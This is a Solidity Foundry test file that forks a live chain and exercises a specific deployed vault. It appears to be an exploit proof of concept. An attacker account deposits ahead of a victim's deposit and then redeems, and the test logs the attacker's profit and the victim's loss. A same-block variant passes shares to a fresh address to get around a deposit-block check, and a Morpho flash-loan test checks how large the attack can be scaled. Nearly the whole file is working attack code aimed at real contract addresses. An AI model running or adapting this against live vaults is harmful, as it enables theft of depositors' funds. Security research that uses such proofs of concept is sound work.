// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20F2 {
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IVF2 {
    function deposit(uint256,address) external returns (uint256);
    function redeem(uint256,address,address) external returns (uint256);
    function previewDeposit(uint256) external view returns (uint256);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function lastDepositBlock(address) external view returns (uint256);
    function transfer(address,uint256) external returns (bool);
}
interface IMorphoF2 {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}
contract BorrowerF2 {
    address constant MORPHO = 0x9D53d5E3bd5E8d4Cbfa6DB1ca238AEA02E651010;
    address public token;
    uint256 public seen;
    constructor(address t){ token=t; IERC20F2(t).approve(MORPHO, type(uint256).max); }
    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender==MORPHO,"not morpho");
        seen = IERC20F2(token).balanceOf(address(this));
        require(seen >= assets, "short");
        IERC20F2(token).approve(MORPHO, assets);
    }
    function run(uint256 assets) external { IMorphoF2(MORPHO).flashLoan(token, assets, ""); }
}
contract AstroFreshTest is Test {
    address constant V = 0x58D2f2D46af20C357885d540A9c02fDD791Ee1CF;
    address constant U = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;
    address constant WHALE = 0x94bAB9693Ba2f6358507eFfcbd372b0660AFfF9d;
    address constant MORPHO = 0x9D53d5E3bd5E8d4Cbfa6DB1ca238AEA02E651010;
    address constant ATT = address(0xBEEF);
    address constant BOB = address(0xB0B);
    address constant FRESH = address(0xCAFE);
    uint256 constant PIN = 145880000;
    IVF2 vault = IVF2(V);
    IERC20F2 usdg = IERC20F2(U);
    function setUp() public {
        vm.createSelectFork("https://robinhood.drpc.org", PIN);
        vm.deal(ATT, 10 ether); vm.deal(BOB, 10 ether); vm.deal(FRESH, 10 ether);
        vm.prank(ATT, ATT); usdg.approve(V, type(uint256).max);
        vm.prank(BOB, BOB); usdg.approve(V, type(uint256).max);
        vm.prank(FRESH, FRESH); usdg.approve(V, type(uint256).max);
    }
    function _fund(address to, uint256 amt) internal { vm.prank(WHALE); usdg.transfer(to, amt); }
    function _run(uint256 A, uint256 B, bool sameBlock) internal {
        _fund(ATT, A); _fund(BOB, B);
        uint256 a0 = usdg.balanceOf(ATT); uint256 b0 = usdg.balanceOf(BOB);
        uint256 g0=gasleft();
        vm.prank(ATT,ATT); uint256 sa = vault.deposit(A, ATT);
        uint256 g1=gasleft();
        if (sameBlock) {
            vm.prank(ATT,ATT); vault.transfer(FRESH, sa);
            vm.prank(BOB,BOB); vault.deposit(B, BOB);
            vm.prank(FRESH,FRESH); uint256 out = vault.redeem(sa, FRESH, FRESH);
            emit log_named_uint("sameBlock A", A/1e6); emit log_named_uint("sameBlock B", B/1e6);
            emit log_named_uint("sameBlock freshOut", out);
            emit log_named_int("sameBlock ATT+FRESH net raw", int256(usdg.balanceOf(ATT)+usdg.balanceOf(FRESH)) - int256(a0));
        } else {
            vm.roll(block.number+1); vm.warp(block.timestamp+2);
            vm.prank(BOB,BOB); uint256 sb = vault.deposit(B, BOB);
            vm.prank(ATT,ATT); uint256 out = vault.redeem(sa, ATT, ATT);
            uint256 g2=gasleft();
            emit log_named_uint("A_usdg6", A); emit log_named_uint("B_usdg6", B);
            emit log_named_uint("attackerShares", sa);
            emit log_named_int("attackerNetRaw", int256(usdg.balanceOf(ATT)) - int256(a0));
            emit log_named_int("victimNetRaw", int256(usdg.balanceOf(BOB)) - int256(b0));
            emit log_named_uint("depositGas", g0-g1); emit log_named_uint("victimPlusRedeemGas", g1-g2);
            vm.roll(block.number+1); vm.warp(block.timestamp+2);
            vm.prank(BOB,BOB); vault.redeem(sb, BOB, BOB);
        }
    }
    function testA490_B10k() public { _run(490e6, 10_000e6, false); }
    function testA490_B100k() public { _run(490e6, 100_000e6, false); }
    function testA490_B1000() public { _run(490e6, 1_000e6, false); }
    function testA100_B10k() public { _run(100e6, 10_000e6, false); }
    function testSameBlock_A490_B10k() public { _run(490e6, 10_000e6, true); }
    function testControl_A490_alone() public {
        _fund(ATT, 490e6);
        uint256 a0 = usdg.balanceOf(ATT);
        vm.prank(ATT,ATT); uint256 sa = vault.deposit(490e6, ATT);
        vm.roll(block.number+1); vm.warp(block.timestamp+2);
        vm.prank(ATT,ATT); vault.redeem(sa, ATT, ATT);
        emit log_named_int("control attacker alone net raw", int256(usdg.balanceOf(ATT)) - int256(a0));
    }
    function testMorphoFlashloan_USDG() public {
        uint256 before = usdg.balanceOf(MORPHO);
        BorrowerF2 b = new BorrowerF2(U);
        uint256 callGas0=gasleft();
        b.run(1000e6);
        emit log_named_uint("morpho USDG before", before);
        emit log_named_uint("morpho USDG after", usdg.balanceOf(MORPHO));
        emit log_named_uint("borrower seen during callback", b.seen());
        emit log_named_uint("borrower final balance", usdg.balanceOf(address(b)));
        emit log_named_uint("flashloan gas", callGas0-gasleft());
        uint256 before2 = usdg.balanceOf(MORPHO);
        b.run(60_000_000e6);
        emit log_named_uint("morpho USDG before2", before2);
        emit log_named_uint("morpho USDG after2", usdg.balanceOf(MORPHO));
        emit log_named_uint("borrower seen2", b.seen());
    }
}
